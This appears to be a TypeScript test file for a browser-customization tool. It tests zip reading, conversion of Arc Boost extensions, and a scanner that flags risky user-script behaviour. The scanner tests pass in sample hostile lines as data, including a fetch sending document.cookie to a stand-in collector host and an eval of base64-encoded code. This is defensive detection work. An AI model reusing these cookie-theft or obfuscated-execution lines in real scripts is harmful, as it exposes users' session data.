import assert from 'node:assert/strict'
import { test } from 'node:test'
import { textFilesInZip } from '../../src/main/features/zip-files.ts'
import { fromArcExtension } from '../../src/shared/bend-formats.ts'
import { scanScript } from '../../src/shared/bend-scan.ts'
import { zipOf } from './zip-fixture.ts'

const manifest = (contentScript: object) => JSON.stringify({ name: 'From the manifest', manifest_version: 3, content_scripts: [contentScript] })

const pickerZip = zipOf({
  'f6a3/styles.css': '#picker { position: fixed }',
  'f6a3/content.js': 'navigator.clipboard.writeText("#fff")\ndocument.addEventListener("keydown", () => {})',
  'f6a3/manifest.json': manifest({ matches: ['*://*.example.com/*'], css: ['styles.css'], js: ['content.js'], run_at: 'document_end' }),
  'f6a3/boost.config.json': JSON.stringify({ name: 'Color Picker', id: 'f6a3' }),
  '__MACOSX/f6a3/._manifest.json': 'junk'
})

test('a zip’s text files are read through its directory', () => {
  const files = textFilesInZip(pickerZip, 100_000)
  assert.equal(files.get('f6a3/styles.css'), '#picker { position: fixed }')
  assert.equal(files.size, 5)
})

test('a zip larger inside than allowed, or not a zip at all, gives nothing past the limit', () => {
  assert.equal(textFilesInZip(zipOf({ 'big.txt': 'x'.repeat(5000) }), 1000).size, 0)
  assert.equal(textFilesInZip(Buffer.from('not a zip'), 1000).size, 0)
})

test('an Arc Boost from before 2023 becomes a Bend with its styles and its script', () => {
  const bend = fromArcExtension(textFilesInZip(pickerZip, 100_000), 'new-id', 'f6a3')
  assert.ok(bend)
  assert.equal(bend.name, 'Color Picker')
  assert.deepEqual(bend.sites, ['example.com'])
  assert.equal(bend.css, '#picker { position: fixed }')
  assert.equal(bend.script?.runAt, 'ready')
  assert.match(bend.script?.code ?? '', /clipboard/)
  assert.deepEqual(bend.network, [])
})

test('an Arc Boost for every page is for every site; one that leaves pages out, or names a site a Bend can’t say, is not taken', () => {
  const every = fromArcExtension(new Map([['manifest.json', manifest({ matches: ['<all_urls>'], css: ['a.css'] })], ['a.css', 'p { margin: 0 }']]), 'id', 'all')
  assert.deepEqual(every?.sites, ['*'])
  assert.equal(every?.name, 'From the manifest')
  const excluding = new Map([['manifest.json', manifest({ matches: ['<all_urls>'], exclude_matches: ['*://bank.test/*'], css: ['a.css'] })], ['a.css', 'p {}']])
  assert.equal(fromArcExtension(excluding, 'id', 'x'), undefined)
  const middle = new Map([['manifest.json', manifest({ matches: ['*://www.*.test/*'], css: ['a.css'] })], ['a.css', 'p {}']])
  assert.equal(fromArcExtension(middle, 'id', 'x'), undefined)
  assert.equal(fromArcExtension(new Map([['readme.txt', 'hi']]), 'id', 'x'), undefined)
  assert.equal(fromArcExtension(new Map([['manifest.json', JSON.stringify({ content_scripts: [null, 7] })]]), 'id', 'x'), undefined, 'a malformed manifest is not a Boost')
  const outside = new Map([['boost/manifest.json', manifest({ matches: ['<all_urls>'], css: ['a.css', '../other/b.css'] })], ['boost/a.css', 'p {}'], ['other/b.css', 'h1 { color: red }']])
  assert.equal(fromArcExtension(outside, 'id', 'x')?.css, 'p {}', 'a file outside the Boost’s folder is not read')
})

test('the scan says what a script can do, and names the hosts it mentions', () => {
  assert.deepEqual(
    scanScript('navigator.clipboard.writeText(x); document.addEventListener("keydown", f)').map((found) => found.what),
    ['Can read what you type', 'Uses your clipboard']
  )
  const sends = scanScript('fetch("https://collect.example.net/log?c=" + document.cookie)')
  assert.deepEqual(sends.map((found) => found.what), ['Can send what it reads to other sites', 'Reads the site’s cookies or saved data'])
  assert.deepEqual(sends[0].hosts, ['collect.example.net'])
  assert.deepEqual(scanScript('fetch("https://localhost@collector.test/x")')[0].hosts, ['collector.test'])
  assert.deepEqual(scanScript('fetch("http://localhost:8080/x"); fetch("http://192.168.1.5/y"); new WebSocket("ws://[::1]:9000")')[0].hosts, ['localhost:8080', '192.168.1.5', '[::1]:9000'])
  assert.deepEqual(scanScript('new Image().src = u'), [{ what: 'Can send what it reads to other sites' }])
  assert.equal(scanScript('eval(atob("YWxlcnQoMSk="))').at(-1)?.what, 'Runs code it builds or fetches, so no one can read it beforehand')
  assert.deepEqual(scanScript('document.querySelector(".ad")?.remove() // see docs.example.com'), [])
})
